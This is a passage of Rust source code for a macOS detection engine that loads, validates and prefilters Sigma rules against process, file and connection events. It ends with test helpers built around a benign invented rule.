        return not_read(Reason::NotParsed(
            "the correlation's record does not list what its steps' records left out".into(),
        ));
    }
    // A step about a kind of event that is not read is not evaluated (`place`), and its rule is
    // refused below before a sequence is made of its steps.
    let docs: Vec<(String, usize, Kind, Option<Vec<String>>)> = (steps.iter().enumerate())
        .filter_map(|(i, (id, keys, s))| Some((id.clone(), at + i, s.kind?, keys.clone())))
        .collect();
    let placement = match (reason, lacking.is_empty()) {
        (Some(r), _) => Err(r.clone()),
        (None, false) => Err(Reason::NeedsFields(lacking.into_iter().collect())),
        (None, true) => crate::sequences::sequence(&c, &docs, source.schema),
    };
    let seq = match placement {
        Ok(seq) => seq,
        Err(reason) => {
            return (
                Loaded {
                    meta: Some(meta),
                    ..Loaded::not_read(file, source, n, reason)
                },
                Vec::new(),
            );
        }
    };
    let mut steps: Vec<Loaded> = steps.into_iter().map(|(_, _, s)| s).collect();
    let mut open = unknown::Open::default();
    open.reads = steps.iter().fold(0, |r, s| r | s.open.reads);
    let mut needs_fields: BTreeSet<String> =
        steps.iter().flat_map(|s| s.needs_fields.clone()).collect();
    needs_fields.extend(seq.needs_fields.iter().cloned());
    let loaded = Loaded {
        meta: Some(meta),
        placement: match branches.is_empty() {
            true => Placement::Evaluated,
            false => Placement::InPart(branches),
        },
        // Of the kinds of its steps, the one collected on the fewest Macs.
        kind: steps
            .iter()
            .filter_map(|s| s.kind)
            .max_by_key(|k| k.index()),
        file_kinds: steps.iter().fold(0, |mask, s| mask | s.file_kinds),
        needs: steps.iter().fold(seq.needs, |k, s| k | s.needs),
        needs_fields: needs_fields.into_iter().collect(),
        open,
        sequence: Some(Box::new(seq)),
        ..Loaded::bare(file, source, n)
    };
    if loaded.file_kinds & crate::events::CONNECTION != 0 {
        for s in &mut steps {
            s.needs |= crate::events::CONNECTIONS_GIVEN;
        }
    }
    (loaded, steps)
}

/// The detection keys in `yaml["detection"]`, with their modifiers.
fn detection_keys(yaml: &Value) -> Vec<&str> {
    let mut keys = Vec::new();
    for (_, selection) in yaml["detection"].as_mapping().into_iter().flatten() {
        let maps: Vec<&serde_norway::Mapping> = match selection {
            Value::Mapping(m) => vec![m],
            Value::Sequence(items) => items.iter().filter_map(Value::as_mapping).collect(),
            _ => Vec::new(),
        };
        keys.extend(
            maps.into_iter()
                .flat_map(|m| m.keys().filter_map(Value::as_str)),
        );
    }
    keys
}

/// Bitmask of field indices within `kind` named in `yaml["detection"]` (all fields if any key
/// compares another field via `fieldref`).
fn detection_fields(yaml: &Value, layout: &Layout, kind: Kind) -> u64 {
    let mut mask = 0u64;
    for key in detection_keys(yaml) {
        let mut parts = key.split('|');
        let Some(name) = parts.next() else { continue };
        if parts.any(|m| m == "fieldref") {
            return u64::MAX;
        }
        if let Some(i) = layout.field(kind, name) {
            mask |= 1u64 << (i - layout.range(kind).start);
        }
    }
    mask
}

/// What of `crate::events::KEEPS` a rule about events of `kind` needs its collector to have
/// kept, from every field its detection names, a folded copy as its field, and those fields.
fn kept_needs(yaml: &Value, source: &Source, kind: Kind) -> (crate::events::Keeps, Vec<String>) {
    let schema = source.schema;
    let mut fields = BTreeSet::new();
    let mut needs = 0;
    for name in detection_keys(yaml)
        .into_iter()
        .filter_map(|k| k.split('|').next())
    {
        let base = schema
            .folded
            .and_then(|p| name.strip_prefix(p))
            .unwrap_or(name);
        let keep = keeps(schema, kind, base);
        if keep != 0 {
            needs |= keep;
            fields.insert(base.to_string());
        }
    }
    (needs, fields.into_iter().collect())
}

/// What of `crate::events::KEEPS` the field `name` of an event of `kind` needs its collector to
/// have kept (`Schema::kept`): what a rule needs for a field its conditions read or, for a
/// sequence rule, a field it is keyed by.
pub(crate) fn keeps(schema: &Schema, kind: Kind, name: &str) -> crate::events::Keeps {
    (schema.kept.iter())
        .find(|(k, f, _)| *k == kind && *f == name)
        .map_or(0, |(_, _, keep)| *keep)
}

/// The alternatives of the upstream rule that a translation recorded as left out, each as a
/// branch that never matches: `needs_fields <field>` names a field the log does not give; any
/// other item, such as a pattern the translation could not carry, is kept as it was written.
/// Without the record, what was left out is not known, and the rule is not evaluated.
fn left_out(record: &Value) -> Result<Vec<Branch>, String> {
    let Some(items) = record["in_part_missing_fields"].as_sequence() else {
        return Err("the translation's record of what it left out is not a list".to_string());
    };
    items
        .iter()
        .map(|item| {
            let said = item
                .as_str()
                .ok_or("the translation's record of what it left out is not text")?;
            let fields = said
                .strip_prefix("needs_fields ")
                .map(|f| vec![f.to_string()])
                .unwrap_or_default();
            Ok(Branch {
                selection: None,
                fields,
                said: Some(said.to_string()),
            })
        })
        .collect()
}

// ---- What a start must hold for a rule to be able to match it. ----
//
// Most starts match no rule, and asking the evaluator is most of the time spent on a start:
// it folds both sides of every comparison anew. So each rule is reduced, once, to a condition
// a start must meet for the rule to be able to match it, made only of texts that must occur in
// a field. One pass of a multi-pattern search over each field of a start then says which texts
// it holds, and only a rule whose condition holds is asked. The answer is the evaluator's.
//
// The condition is derived from the rule as the evaluator reads it (`sigma-rust` 0.7.0): a
// string value, whatever its modifier among `contains`, `startswith`, `endswith`, `cased` and
// `all`, becomes a wildcard pattern whose literal runs must each occur, in that order, in the
// value folded one character at a time with `char::to_lowercase`, or as it is under `cased`; a
// field the start does not give matches nothing; a selection is all of its fields, a list of
// maps one of them; `not` binds closer than `and`, and `and` than `or`; `1 of` a name pattern
// is one of every selection the pattern could name, `all of` all of those it surely names, the
// names that begin with what stands before its last `*`. Each text here is a run
// of a value cut at `*`, `?` and `\`, folded the same way, so it lies within one such run and
// must occur wherever the value matches. The first run must also begin the field when nothing
// stands before it, neither a wildcard nor the `*` that `contains` and `endswith` put there,
// and the last must end it when nothing stands after it. Whatever is not read here exactly,
// another modifier, a value that is not a string, a keyword list, a condition with any other
// word, and whatever stands under `not`, needs nothing, and such a rule is asked as before.

/// Where in a field's value a text must be.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
enum Place {
    Within,
    Start,
    End,
    Exact,
}

/// The texts the rules need, each numbered: in which field, where, and the text folded.
type Wanted = BTreeMap<(usize, Place, String), usize>;

/// A condition a start must meet for a rule to be able to match it.
#[derive(Clone, Debug, PartialEq)]
enum Need {
    /// Nothing can be said: the rule is asked.
    Any,
    /// The rule matches no start.
    Never,
    /// The field's value, folded, holds this text where it must, by its number in `Wanted`.
    Holds(usize),
    All(Vec<Need>),
    OneOf(Vec<Need>),
}

impl Need {
    fn holds(&self, held: &[bool]) -> bool {
        match self {
            Need::Any => true,
            Need::Never => false,
            Need::Holds(i) => held[*i],
            Need::All(all) => all.iter().all(|n| n.holds(held)),
            Need::OneOf(any) => any.iter().any(|n| n.holds(held)),
        }
    }

    fn mark_used(&self, used: &mut [bool]) {
        match self {
            Need::Any | Need::Never => {}
            Need::Holds(i) => used[*i] = true,
            Need::All(parts) | Need::OneOf(parts) => {
                for p in parts {
                    p.mark_used(used);
                }
            }
        }
    }

    fn remap(&mut self, map: &[usize]) {
        match self {
            Need::Any | Need::Never => {}
            Need::Holds(i) => *i = map[*i],
            Need::All(parts) | Need::OneOf(parts) => {
                for p in parts {
                    p.remap(map);
                }
            }
        }
    }
}

/// All of them, made as small as what they say allows.
fn all(parts: Vec<Need>) -> Need {
    let mut kept = Vec::new();
    for p in parts {
        match p {
            Need::Never => return Need::Never,
            Need::Any => {}
            p => kept.push(p),
        }
    }
    match kept.len() {
        0 => Need::Any,
        1 => kept.remove(0),
        _ => Need::All(kept),
    }
}

/// One of them, made as small as what they say allows.
fn one_of(parts: Vec<Need>) -> Need {
    let mut kept = Vec::new();
    for p in parts {
        match p {
            Need::Any => return Need::Any,
            Need::Never => {}
            p => kept.push(p),
        }
    }
    match kept.len() {
        0 => Need::Never,
        1 => kept.remove(0),
        _ => Need::OneOf(kept),
    }
}

/// A value folded as the evaluator folds what it compares: each character on its own.
fn fold(s: &str) -> String {
    if s.is_ascii() {
        s.to_ascii_lowercase()
    } else {
        s.chars().flat_map(char::to_lowercase).collect()
    }
}

/// `fold`, borrowing when `s` is already lowercase ASCII.
fn fold_cow(s: &str) -> Cow<'_, str> {
    if s.bytes().all(|b| b.is_ascii() && !b.is_ascii_uppercase()) {
        Cow::Borrowed(s)
    } else {
        Cow::Owned(fold(s))
    }
}

/// The need of a rule about events of `kind` given in `layout`, from its YAML. `texts` numbers
/// each text a field must hold.
fn need(yaml: &Value, layout: &Layout, kind: Kind, texts: &mut Wanted) -> Need {
    let Some(detection) = yaml["detection"].as_mapping() else {
        return Need::Any;
    };
    let Some(condition) = yaml["detection"]["condition"].as_str() else {
        return Need::Any;
    };
    let mut selections = BTreeMap::new();
    for (name, value) in detection {
        match name.as_str() {
            Some("condition") => {}
            Some(name) => {
                selections.insert(name.to_string(), selection_need(value, layout, kind, texts));
            }
            None => return Need::Any,
        }
    }
    Condition::parse(condition, &selections).unwrap_or(Need::Any)
}

fn selection_need(value: &Value, layout: &Layout, kind: Kind, texts: &mut Wanted) -> Need {
    let map_need = |m: &serde_norway::Mapping, texts: &mut Wanted| {
        all(m
            .iter()
            .map(|(k, v)| match k.as_str() {
                Some(k) => field_need(k, v, layout, kind, texts),
                None => Need::Any,
            })
            .collect())
    };
    match value {
        Value::Mapping(m) => map_need(m, texts),
        Value::Sequence(items) if !items.is_empty() && items.iter().all(Value::is_mapping) => {
            one_of(
                items
                    .iter()
                    .filter_map(Value::as_mapping)
                    .map(|m| map_need(m, texts))
                    .collect(),
            )
        }
        _ => Need::Any,
    }
}

fn field_need(key: &str, value: &Value, layout: &Layout, kind: Kind, texts: &mut Wanted) -> Need {
    let mut parts = key.split('|');
    let name = parts.next().unwrap_or_default();
    let mut every = false;
    // Whether the value's first run begins the field and its last ends it.
    let (mut start, mut end) = (true, true);
    for modifier in parts {
        match modifier.to_lowercase().as_str() {
            "contains" => (start, end) = (false, false),
            "startswith" => end = false,
            "endswith" => start = false,
            "cased" => {}
            "all" => every = true,
            _ => return Need::Any,
        }
    }
    // Numbered among every kind's fields, as `Layout::forms` lays out the values.
    let Some(field) = layout.field(kind, name) else {
        return Need::Never;
    };
    let values: Vec<&Value> = match value {
        Value::Sequence(items) => items.iter().collect(),
        v => vec![v],
    };
    let needs = values
        .into_iter()
        .map(|v| match v {
            Value::String(s) => text_need(field, s, start, end, texts),
            _ => Need::Any,
        })
        .collect();
    if every { all(needs) } else { one_of(needs) }
}

/// What a value needs of a field: its longest run between wildcards and escapes within it,
/// its first run at the start when `start`, its last at the end when `end`, each folded. A run
/// that is empty needs nothing.
fn text_need(field: usize, value: &str, start: bool, end: bool, texts: &mut Wanted) -> Need {
    let runs: Vec<&str> = value.split(['*', '?', '\\']).collect();
    let mut wanted = |place: Place, run: Option<&&str>| match run {
        Some(run) if !run.is_empty() => {
            let next = texts.len();
            Need::Holds(*texts.entry((field, place, fold(run))).or_insert(next))
        }
        _ => Need::Any,
    };
    if start && end && runs.len() == 1 {
        return wanted(Place::Exact, runs.first());
    }
    let longest = runs.iter().max_by_key(|run| run.chars().count());
    all(vec![
        wanted(Place::Within, longest),
        if start {
            wanted(Place::Start, runs.first())
        } else {
            Need::Any
        },
        if end {
            wanted(Place::End, runs.last())
        } else {
            Need::Any
        },
    ])
}

/// What a rule's condition is read into (`Condition`): what an event must hold for the rule to be
/// able to match it (`Need`), or where each selection stands, under `not` or not
/// (`unknown::Polarity`).
trait Logic: Clone {
    /// Whether `all of` a pattern stands for only the selections it surely names, those that begin
    /// with what stands before its last `*`, as a need may leave out what it is not sure of; else
    /// for every selection the pattern may name.
    const SURE: bool;
    fn and(parts: Vec<Self>) -> Self;
    fn or(parts: Vec<Self>) -> Self;
    fn not(self) -> Self;
    /// `1 of` or `all of` a pattern that names no selection.
    fn nothing() -> Self;
}

impl Logic for Need {
    const SURE: bool = true;
    fn and(parts: Vec<Need>) -> Need {
        all(parts)
    }
    fn or(parts: Vec<Need>) -> Need {
        one_of(parts)
    }
    /// What stands under `not` needs nothing: its being false is not a text a start holds.
    fn not(self) -> Need {
        Need::Any
    }
    fn nothing() -> Need {
        Need::Any
    }
}

/// A rule's condition read by the evaluator's grammar: a selection by its name, `1 of` or `all of`
/// a name pattern or `them`, `not`, `and`, `or` and parentheses. Any other word, or a condition
/// left unread, gives `None`: the rule then needs nothing, and is not judged where a field it
/// reads is not known.
struct Condition<'a, T> {
    words: Vec<&'a str>,
    at: usize,
    selections: &'a BTreeMap<String, T>,
}

impl<'a, T: Logic> Condition<'a, T> {
    fn parse(text: &'a str, selections: &'a BTreeMap<String, T>) -> Option<T> {
        // The evaluator's lexer counts characters where it cuts bytes, so it reads a condition
        // that is not ASCII otherwise than its words say.
        if !text.is_ascii() {
            return None;
        }
        let mut words = Vec::new();
        let mut start = None;
        for (i, c) in text.char_indices() {
            let cut = c == '(' || c == ')' || c.is_ascii_whitespace();
            match (cut, start) {
                (true, Some(s)) => {
                    words.push(&text[s..i]);
                    start = None;
                }
                (false, None) => start = Some(i),
                _ => {}
            }
            if c == '(' || c == ')' {
                words.push(&text[i..i + 1]);
            }
        }
        if let Some(s) = start {
            words.push(&text[s..]);
        }
        let mut c = Condition {
            words,
            at: 0,
            selections,
        };
        let read = c.or()?;
        (c.at == c.words.len()).then_some(read)
    }

    fn peek(&self) -> Option<String> {
        self.words.get(self.at).map(|w| w.to_ascii_lowercase())
    }

    fn next(&mut self) -> Option<&'a str> {
        let w = self.words.get(self.at).copied();
        self.at += 1;
        w
    }

    fn or(&mut self) -> Option<T> {
        let mut parts = vec![self.and()?];
        while self.peek().as_deref() == Some("or") {
            self.at += 1;
            parts.push(self.and()?);
        }
        Some(T::or(parts))
    }

    fn and(&mut self) -> Option<T> {
        let mut parts = vec![self.unary()?];
        while self.peek().as_deref() == Some("and") {
            self.at += 1;
            parts.push(self.unary()?);
        }
        Some(T::and(parts))
    }

    fn unary(&mut self) -> Option<T> {
        if self.peek().as_deref() == Some("not") {
            self.at += 1;
            return Some(self.unary()?.not());
        }
        self.primary()
    }

    fn primary(&mut self) -> Option<T> {
        let word = self.next()?;
        match word.to_ascii_lowercase().as_str() {
            "(" => {
                let read = self.or()?;
                (self.next()? == ")").then_some(read)
            }
            q @ ("1" | "all") => {
                if !self.next()?.eq_ignore_ascii_case("of") {
                    return None;
                }
                let target = self.next()?;
                let them = target.eq_ignore_ascii_case("them");
                let every = q == "all";
                let named: Vec<T> = if them {
                    self.selections.values().cloned().collect()
                } else if every && T::SURE {
                    // `all of` is held to names it surely covers: those that begin with what
                    // stands before its last `*`, read as it is written.
                    let prefix = target.strip_suffix('*')?;
                    self.selections
                        .iter()
                        .filter(|(n, _)| n.starts_with(prefix))
                        .map(|(_, read)| read.clone())
                        .collect()
                } else {
                    // Every name the pattern could cover.
                    self.selections
                        .iter()
                        .filter(|(n, _)| glob(target, n))
                        .map(|(_, read)| read.clone())
                        .collect()
                };
                if named.is_empty() {
                    return Some(T::nothing());
                }
                Some(if every { T::and(named) } else { T::or(named) })
            }
            _ => self.selections.get(word).cloned(),
        }
    }
}

/// Whether a name matches a pattern in which `*` stands for any run of characters.
fn glob(pattern: &str, name: &str) -> bool {
    let mut parts = pattern.split('*');
    let first = parts.next().unwrap();
    let Some(last) = parts.next_back() else {
        return first == name;
    };
    let Some(mut rest) = name.strip_prefix(first).and_then(|s| s.strip_suffix(last)) else {
        return false;
    };
    for part in parts {
        let Some(at) = rest.find(part) else {
            return false;
        };
        rest = &rest[at + part.len()..];
    }
    true
}

/// The texts the rules need, per field: one automaton that finds every text wanted within the
/// field in one pass, a map for exact whole-field matches, and the texts wanted at its start or
/// end, each with its number.
struct Texts {
    count: usize,
    fields: Vec<FieldTexts>,
    /// Field indices with at least one wanted text, partitioned by `Kind::index`.
    active: [Vec<usize>; 3],
}

struct FieldTexts {
    within: Option<(aho_corasick::AhoCorasick, Vec<usize>)>,
    exact: HashMap<String, usize>,
    ends: Vec<(Place, String, usize)>,
}

impl Texts {
    /// For the fields of each kind from `at` on (`Layout::at`); `None` when an automaton cannot be
    /// built, and then every rule is asked.
    fn new(texts: &Wanted, at: [usize; 4]) -> Option<Texts> {
        let count = at[3];
        let mut fields = Vec::with_capacity(count);
        let mut active: [Vec<usize>; 3] = Default::default();
        for field in 0..count {
            let mine = || texts.iter().filter(move |((f, _, _), _)| *f == field);
            let (needles, ids): (Vec<&String>, Vec<usize>) = mine()
                .filter(|((_, place, _), _)| *place == Place::Within)
                .map(|((_, _, text), id)| (text, *id))
                .unzip();
            // A DFA: a few hundred short texts make a small one, and it reads a long command
            // line several times faster than the default automaton.
            let within = if needles.is_empty() {
                None
            } else {
                let automaton = aho_corasick::AhoCorasick::builder()
                    .kind(Some(aho_corasick::AhoCorasickKind::DFA))
                    .build(&needles)
                    .ok()?;
                Some((automaton, ids))
            };
            let exact: HashMap<String, usize> = mine()
                .filter(|((_, place, _), _)| *place == Place::Exact)
                .map(|((_, _, text), id)| (text.clone(), *id))
                .collect();
            let ends: Vec<(Place, String, usize)> = mine()
                .filter(|((_, place, _), _)| matches!(place, Place::Start | Place::End))
                .map(|((_, place, text), id)| (*place, text.clone(), *id))
                .collect();
            if within.is_some() || !exact.is_empty() || !ends.is_empty() {
                active[at[1..3].iter().filter(|a| field >= **a).count()].push(field);
            }
            fields.push(FieldTexts {
                within,
                exact,
                ends,
            });
        }
        Some(Texts {
            count: texts.len(),
            fields,
            active,
        })
    }

    /// Which texts the values of an event of `kind` hold where they must, by their numbers. Every
    /// occurrence of every text within is reported, those inside another included, so a text
    /// is missed only if it is not there. A field whose parent group is in `unknown` is not
    /// known: it may hold any text, so every text wanted of it is held.
    fn held(&self, layout: &Layout, kind: Kind, form: &mut Form, unknown: Unknown) -> Vec<bool> {
        let mut held = vec![false; self.count];
        for &f in &self.active[kind.index()] {
            let field = &self.fields[f];
            if layout.parent[f] & unknown != 0 {
                let within = field.within.iter().flat_map(|(_, ids)| ids);
                let ends = field.ends.iter().map(|(_, _, id)| id);
                for id in within.chain(ends).chain(field.exact.values()) {
                    held[*id] = true;
                }
                continue;
            }
            let base_idx = layout.folded_of[f].unwrap_or(f);
            let Some(value) = form.get(layout, base_idx) else {
                continue;
            };
            let folded = fold_cow(value);
            if let Some(&id) = field.exact.get(folded.as_ref()) {
                held[id] = true;
            }
            if let Some((automaton, ids)) = &field.within {
                for m in automaton.find_overlapping_iter(folded.as_ref()) {
                    held[ids[m.pattern().as_usize()]] = true;
                }
            }
            for (place, text, id) in &field.ends {
                held[*id] = match place {
                    Place::Start => folded.starts_with(text.as_str()),
                    _ => folded.ends_with(text.as_str()),
                };
            }
        }
        held
    }
}

/// Why a file with a merge key is refused.
const MERGES: &str = "the file has a merge key `<<`, which YAML readers read differently";

/// Whether YAML holds a merge key `<<` anywhere.
fn merges(v: &Value) -> bool {
    match v {
        Value::Mapping(m) => m
            .iter()
            .any(|(k, v)| k.as_str() == Some("<<") || merges(k) || merges(v)),
        Value::Sequence(s) => s.iter().any(merges),
        Value::Tagged(t) => merges(&t.value),
        _ => false,
    }
}

/// Whether a rule file has the shape its set's files have; the reason when it does not.
///
/// No mapping anywhere has the key `<<`. YAML 1.1 parsers that apply merge keys would read the
/// keys it brings in, and the parser here keeps it as a key of its own, so a file with one means
/// different things to different readers. This holds for every set.
///
/// A file of a translated set is exactly what the translator writes: its top keys are among
/// those the translator writes, its record has exactly the record's keys, and every key is a
/// plain string. Its level then follows from its set: a set that states no level has no `level`
/// key, since the translator writes none, and a null `severity` and `risk_score` in the record;
/// a translated set that states levels has the rule's `level` as the record's `severity`, as the
/// translator copies it. An allow-list, so a key the translator never writes, in whatever case
/// or spelling, is refused rather than ignored.
///
/// A sequence rule's documents have the shapes the translator gives them (`Doc`).
fn shape(yaml: &Value, source: &Source, doc: Doc) -> Result<(), String> {
    if merges(yaml) {
        return Err(MERGES.into());
    }
    let Some(t) = &source.translation else {
        return Ok(());
    };
    let (top, record): (Vec<&str>, Vec<&str>) = match doc {
        Doc::Rule => (t.keys.to_vec(), t.record_keys.to_vec()),
        Doc::Step => {
            let top = STEP_KEYS.iter().copied().chain([t.record]).collect();
            (top, STEP_RECORD.to_vec())
        }
        Doc::Correlation => (
            (t.keys.iter().copied())
                .filter(|k| !["logsource", "detection"].contains(k))
                .chain(["correlation"])
                .collect(),
            (t.record_keys.iter().copied())
                .filter(|k| !PER_EVENT.contains(k))
                .chain(SEQUENCE_RECORD)
                .collect(),
        ),
    };
    // The keys of a mapping that is one, each a plain string; `None` when one is not.
    let keys = |v: &Value| -> Option<Vec<String>> {
        v.as_mapping()?
            .keys()
            .map(|k| k.as_str().map(str::to_string))
            .collect()
    };
    let Some(has_top) = keys(yaml) else {
        return Err("the file is not a mapping of plain keys".into());
    };
    if let Some(k) = has_top.iter().find(|k| !top.contains(&k.as_str())) {
        return Err(format!("the translator writes no key {k:?}"));
    }
    let Some(mut has) = keys(&yaml[t.record]) else {
        return Err(format!(
            "the translation's record `{}` is missing or not a mapping of plain keys",
            t.record
        ));
    };
    let mut wants: Vec<String> = record.iter().map(|k| k.to_string()).collect();
    has.sort();
    wants.sort();
    if has != wants {
        return Err(format!(
            "the translation's record has the keys {has:?}, and the translator writes {wants:?}"
        ));
    }
    let severity = &yaml[t.record]["severity"];
    if doc == Doc::Step {
        // A step is weighed by its sequence and states nothing of a level.
    } else if source.states_levels {
        if severity.as_str().is_none() || *severity != yaml["level"] {
            return Err("the translation's `severity` is not the rule's `level`".into());
        }
    } else if !severity.is_null() || !yaml[t.record]["risk_score"].is_null() {
        return Err(
            "the set states no level, and the translation's `severity` or `risk_score` is not null"
                .into(),
        );
    }
    Ok(())
}

/// A rule is evaluated only with an id, so that a match can be named, and with a level, so that
/// it can be weighed, unless its set states none: then it is evaluated without one. That a file
/// of such a set states no level is its shape's to hold (`shape`).
fn meta(yaml: &Value, source: &'static Source, steps: usize) -> Result<Meta, String> {
    // The evaluator refuses a level or status that is not Sigma's; it allows none.
    fn one_of<T: Copy>(table: &[(&str, T)], key: &str, yaml: &Value) -> Result<T, String> {
        let value = yaml[key].as_str();
        table
            .iter()
            .find(|(n, _)| Some(*n) == value)
            .map(|(_, v)| *v)
            .ok_or(format!("the rule has no {key}"))
    }
    let id = yaml["id"].as_str().ok_or("the rule has no id")?.to_string();
    let level = if source.states_levels {
        Some(one_of(&LEVELS, "level", yaml)?)
    } else {
        None
    };
    Ok(Meta {
        name: format!("{}:{id}", source.name),
        id,
        title: yaml["title"]
            .as_str()
            .ok_or("the rule has no title")?
            .to_string(),
        level,
        status: one_of(&STATUSES, "status", yaml)?,
        author: yaml["author"].as_str().map(str::to_string),
        techniques: (yaml["tags"].as_sequence().into_iter().flatten())
            .filter_map(Value::as_str)
            .filter_map(|t| t.strip_prefix("attack.t"))
            .map(|t| format!("T{t}"))
            .collect(),
        description: yaml["description"].as_str().map(str::to_string),
        // Sigma writes it as a list of strings. Anything else is not read as notes.
        false_positives: (yaml["falsepositives"].as_sequence().into_iter())
            .filter_map(|items| items.iter().map(Value::as_str).collect::<Option<Vec<_>>>())
            .flatten()
            .map(|item| item.split_whitespace().collect::<Vec<_>>().join(" "))
            .filter(|item| !item.is_empty())
            .collect(),
        source,
        steps,
    })
}

/// The field of a connection known for some connections alone.
const DOMAIN: &str = "destination.domain";

/// Places a parsed rule. A selection is a map of fields, all of which must match, or a list of
/// such maps, one of which must. A map that names a field a program start does not give can
/// never match: the evaluator takes an absent field as not matching. If every map of some
/// selection is like that, the rule is not evaluated, whatever its condition says, since
/// reading the condition is the evaluator's. If only some maps are, the rest of each selection
/// still matches as the rule means, so the rule is evaluated in part and those maps are named.
/// The fields are those the rule's schema gives (`layout`). The alternatives a translation left
/// out (`left`) never match either, and make a rule that is otherwise whole evaluated in part.
fn place(yaml: &Value, layout: &Layout, left: Vec<Branch>) -> Placement {
    let category = yaml["logsource"]["category"].as_str().unwrap_or_default();
    // A set that gives a kind no fields has no rule this build can ask about it.
    let kind = Kind::of(category).filter(|k| !layout.names(*k).is_empty());
    let Some(kind) = kind else {
        return Placement::NotEvaluated(Reason::NeedsEvents(category.to_string()));
    };
    let fields = layout.names(kind);
    let given = |f: &&str| fields.iter().any(|n| n == f);
    // A connection's name is given for some alone. A rule that asks for one to be absent would
    // match what is only not known.
    let name_of = |(key, value): (&Value, &Value)| {
        let mut parts = key.as_str().unwrap_or_default().split('|');
        let field = parts.next().unwrap_or_default();
        let field = (layout.schema.folded)
            .and_then(|p| field.strip_prefix(p))
            .unwrap_or(field);
        let named = kind == Kind::Connection && field == DOMAIN;
        let absent = value.is_null()
            || value
                .as_sequence()
                .is_some_and(|v| v.iter().any(Value::is_null))
            || parts.any(|m| m == "exists");
        named.then_some(absent)
    };
    let mut dead = left;
    let mut lacking_all = BTreeSet::new();
    let mut a_selection_is_dead = false;
    for (name, selection) in yaml["detection"].as_mapping().into_iter().flatten() {
        let Some(name) = name.as_str().filter(|n| *n != "condition") else {
            continue;
        };
        let maps: Vec<&serde_norway::Mapping> = match selection {
            Value::Mapping(m) => vec![m],
            Value::Sequence(items) if items.iter().all(Value::is_mapping) => {
                items.iter().filter_map(Value::as_mapping).collect()
            }
            _ => return Placement::NotEvaluated(Reason::KeywordSearch),
        };
        let mut alive = false;
        for map in maps {
            let lacking: BTreeSet<&str> = map
                .keys()
                .filter_map(Value::as_str)
                .filter_map(|k| k.split('|').next())
                .filter(|f| !given(f))
                .collect();
            let by_name: Vec<bool> = map.iter().filter_map(name_of).collect();
            if by_name.contains(&true) {
                return Placement::NotEvaluated(Reason::NeedsFields(vec![DOMAIN.to_string()]));
            }
            if !by_name.is_empty() {
                dead.push(Branch {
                    selection: Some(name.to_string()),
                    fields: vec![DOMAIN.to_string()],
                    said: None,
                });
            }
            if lacking.is_empty() {
                alive = true;
            } else {
                lacking_all.extend(lacking.iter().map(|f| f.to_string()));
                dead.push(Branch {
                    selection: Some(name.to_string()),
                    fields: lacking.into_iter().map(str::to_string).collect(),
                    said: None,
                });
            }
        }
        a_selection_is_dead |= !alive;
    }
    if a_selection_is_dead {
        Placement::NotEvaluated(Reason::NeedsFields(lacking_all.into_iter().collect()))
    } else if dead.is_empty() {
        Placement::Evaluated
    } else {
        Placement::InPart(dead)
    }
}

/// No field of a program start needs the script kept today, so a set whose schema says one does
/// stands in for one in tests.
#[cfg(test)]
pub(crate) mod testing {
    use super::*;

    static SCHEMA: Schema = Schema {
        process: &crate::events::ECS_FIELDS,
        file: &crate::events::FILE_ECS_FIELDS,
        connection: &[],
        numbers: &[],
        booleans: &[],
        links: false,
        folded: None,
        kept: &[(
            Kind::Process,
            "process.working_directory",
            crate::events::SCRIPT,
        )],
    };

    // Not a translated set: its one rule is written here, not by a translator.
    static SET: Source = Source {
        schema: &SCHEMA,
        translation: None,
        ..ELASTIC
    };

    /// The translation's record as the translator writes one for a rule of `source`: every key
    /// of its record, with `severity` as given (a quoted level, or `null`), a risk score that
    /// is null with it, `kinds` as `["create", "rename"]`, and `left_out` as the list of what it
    /// left out. The other keys, which nothing here reads, are null.
    pub fn record_of(source: &Source, severity: &str, left_out: &str) -> String {
        let t = source.translation.as_ref().unwrap();
        let fields: Vec<String> = t
            .record_keys
            .iter()
            .map(|k| match *k {
                "severity" => format!("\"severity\": {severity}"),
                "risk_score" if severity == "null" => "\"risk_score\": null".to_string(),
                "risk_score" => "\"risk_score\": 47".to_string(),
                "kinds" => "\"kinds\": [\"create\", \"rename\"]".to_string(),
                "in_part_missing_fields" => format!("\"in_part_missing_fields\": [{left_out}]"),
                k => format!("\"{k}\": null"),
            })
            .collect();
        format!("{}: {{{}}}\n", t.record, fields.join(", "))
    }

    /// One rule of that set, about program starts: it fires on a start whose working directory
    /// is not `/tmp`, so on one without a working directory too.
    pub fn process_kept() -> Rules {
        Rules::load_as(
            &SET,
            &[(
                "cwd.yml",
                "title: Invented cwd\nid: 00000000-0000-4000-8000-000000000010\nstatus: test\n\
                 level: high\nlogsource: {\"product\": \"macos\", \"category\": \"process_creation\"}\n\
                 detection:\n  s1: {\"process.working_directory|cased\": [\"/tmp\"]}\n  condition: \"not s1\"\n",
            )],
        )
    }
}

#[cfg(test)]
mod tests {
    use super::testing::record_of;
    use super::*;
    use crate::contract::v1;
    use serde_json::{Value as Json, json};

    pub(super) fn start(image: &str, args: &[&str], parent: &str) -> ProcessStart {
        parented(ProcessStart {
            executable: image.to_string(),
            args: args.iter().map(|a| a.to_string()).collect(),
            parent_executable: Some(parent.to_string()),
            ..ProcessStart::default()
        })
    }

    /// A start as the reader gives one a collector that keeps who each process is wrote, with a
    /// writer of connections there, whose image before the `exec` is its parent's program: the
    /// parent found as the image at fork,
    /// its arguments not known; not found when the start names no such image.
    pub(super) fn parented(mut s: ProcessStart) -> ProcessStart {
        use crate::parents::{Cause, Found, Parent};
        s.kept = crate::events::ALL_KEPT | crate::events::CONNECTIONS_GIVEN;
        let found = match s.parent_executable {
            Some(_) => Found::ImageAtFork,
            None => Found::Nothing,
        };
        s.parent_seen = Some(Box::new(Parent {
            found,
            program: s.parent_executable.as_deref().map(Into::into),
            cause: Some(Cause::ParentStartNotInLog),
            at: None,
            origin: None,
            args: None,
            signer: None,
        }));
        s
    }

    /// A file created at `path`, or renamed there from `from`, by `image`.
    fn file(image: &str, path: &str, from: Option<&str>) -> FileEvent {
        FileEvent {
            timestamp: "2026-10-04T00:00:02.000002Z".into(),
            action: if from.is_some() { "rename" } else { "create" },
            path: path.into(),
            source: from.map(str::to_string),
            executable: image.into(),
            ..FileEvent::default()
        }
    }

    fn fired<'e>(rules: &Rules, s: impl Into<Subject<'e>>) -> Vec<String> {
        rules
            .evaluate(s)
            .iter()
            .map(|m| m.meta.id.clone())
            .collect()
    }

    /// The rules a start makes `evaluate` ask, in every schema, by their files.
